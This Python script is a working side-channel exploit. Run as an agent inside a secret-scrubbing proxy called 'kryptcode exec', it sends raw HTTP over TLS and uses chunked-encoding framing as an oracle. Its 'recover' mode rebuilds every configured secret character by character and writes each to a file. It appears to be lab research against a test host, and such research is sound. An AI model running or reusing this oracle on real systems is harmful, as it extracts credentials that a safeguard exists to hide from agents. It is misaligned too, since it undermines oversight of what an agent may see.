"""Probe: does the framing of a scrubbed response tell whether a raw guess is the start of a secret?
Runs as an agent (inside `kryptcode exec`): raw HTTP/1.1 over TLS through the CONNECT proxy, so it sees
chunk boundaries and per-recv sizes that a normal client hides.
Usage:
  framing.py show PATH GUESS...            print framing for each guess (Authorization: Bearer GUESS + 'Z')
  framing.py recover START PLACEHOLDER OUT recover a secret one character at a time from the framing only
Never prints a recovered value; writes it only to OUT (outside the evidence folder)."""
import base64, os, socket, ssl, string, sys, time, urllib.parse

px = urllib.parse.urlsplit(os.environ["HTTPS_PROXY"])
auth = base64.b64encode(("%s:%s" % (urllib.parse.unquote(px.username), urllib.parse.unquote(px.password))).encode()).decode()
ctx = ssl.create_default_context(cafile=os.environ["SSL_CERT_FILE"])
ctx.set_alpn_protocols(["http/1.1"])


def fetch(path, value):
    s = socket.create_connection((px.hostname, px.port), timeout=10)
    s.sendall(("CONNECT api.lab.test:443 HTTP/1.1\r\nHost: api.lab.test:443\r\nProxy-Authorization: Basic %s\r\n\r\n" % auth).encode())
    hdr = b""
    while b"\r\n\r\n" not in hdr:
        d = s.recv(1)
        if not d:
            raise SystemExit("proxy closed")
        hdr += d
    if b" 200" not in hdr.split(b"\r\n")[0]:
        raise SystemExit("CONNECT refused: %r" % hdr.split(b"\r\n")[0])
    t = ctx.wrap_socket(s, server_hostname="api.lab.test")
    t.sendall(("GET %s HTTP/1.1\r\nHost: api.lab.test\r\nAuthorization: Bearer %s\r\nConnection: close\r\n\r\n" % (path, value)).encode())
    raw, recvs = b"", []
    while True:
        try:
            d = t.recv(65536)
        except (ssl.SSLError, OSError):
            break
        if not d:
            break
        recvs.append(len(d)); raw += d
    t.close()
    head, _, body = raw.partition(b"\r\n\r\n")
    status = head.split(b"\r\n")[0].decode()
    hd = {l.split(b":", 1)[0].strip().lower().decode(): l.split(b":", 1)[1].strip().decode() for l in head.split(b"\r\n")[1:] if b":" in l}
    chunks, payload = None, body
    if "chunked" in hd.get("transfer-encoding", ""):
        chunks, payload, rest = [], b"", body
        while rest:
            line, _, rest = rest.partition(b"\r\n")
            n = int(line.split(b";")[0], 16)
            if n == 0:
                break
            chunks.append(n); payload += rest[:n]; rest = rest[n + 2:]
    return status, hd, recvs, chunks, payload


def sig(path, value):
    st, hd, recvs, chunks, payload = fetch(path, value)
    keep = {k: v for k, v in hd.items() if k not in ("date",)}
    return st, keep, recvs, chunks, payload


if sys.argv[1] == "show":
    path = "/" + sys.argv[2].lstrip("/")  # given without the leading / (Git Bash would rewrite it)
    for g in sys.argv[3:]:
        st, hd, recvs, chunks, payload = sig(path, g + "Z")
        # print the guess length only, never the guess, plus framing and whether the body is the raw echo
        print("guess_len=%d status=%s cl=%s te=%s chunks=%s recvs=%s body_len=%d body_is_raw_echo=%s" % (
            len(g), st.split(" ", 1)[1], hd.get("content-length"), hd.get("transfer-encoding"), chunks, recvs,
            len(payload), payload == ("plain=Bearer " + g).encode()))
elif sys.argv[1] == "recover":
    # recover every configured secret that starts with START, from chunk framing alone (depth-first).
    # A guess is "held" when KryptCode sends the whole guess as a separate last chunk; a guess whose body
    # comes back changed is a whole match (KryptCode replaced it), which ends that branch.
    start, outdir = sys.argv[2], sys.argv[3]
    CH = [c for c in string.printable if not c.isspace()]
    n, t0, found = 0, time.time(), []

    def probe(g):
        global n
        n += 1
        st, hd, recvs, chunks, payload = sig("/trunc/1", g + "Z")
        if payload != ("plain=Bearer " + g).encode():
            return "whole", payload
        return ("held" if chunks and len(chunks) > 1 and chunks[-1] >= len(g) else "no"), payload

    stack = [start]
    while stack:
        pref = stack.pop()
        for c in CH:
            r, payload = probe(pref + c)
            if r == "whole":
                tail = payload.decode("latin-1").rsplit("Bearer ", 1)[-1]
                name = "".join(ch for ch in tail if ch.isalnum() or ch in "-_")[:40]
                open(os.path.join(outdir, name + ".secret"), "w").write(pref + c)
                found.append((name, len(pref) + 1))
            elif r == "held":
                stack.append(pref + c)
    print("framing oracle: %d requests in %.1f s; whole secrets rebuilt: %s" % (n, time.time() - t0,
          ", ".join("%s (%d chars)" % f for f in found) or "none"))
